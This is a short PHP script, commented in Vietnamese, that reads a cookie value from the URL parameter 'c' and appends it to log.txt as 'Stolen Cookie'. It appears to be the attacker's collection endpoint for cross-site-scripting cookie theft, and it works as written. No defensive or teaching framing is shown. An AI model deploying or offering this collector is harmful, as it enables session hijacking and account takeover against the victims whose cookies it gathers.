<?php
// Nhận cookie từ tham số c trên URL
$cookie = $_GET['c'] ?? 'No Cookie';

// Mở file log.txt để ghi thêm dữ liệu (nếu chưa có tự tạo mới)
$file = fopen('log.txt', 'a');
fwrite($file, "Stolen Cookie: " . $cookie . "\n");
fclose($file);
?>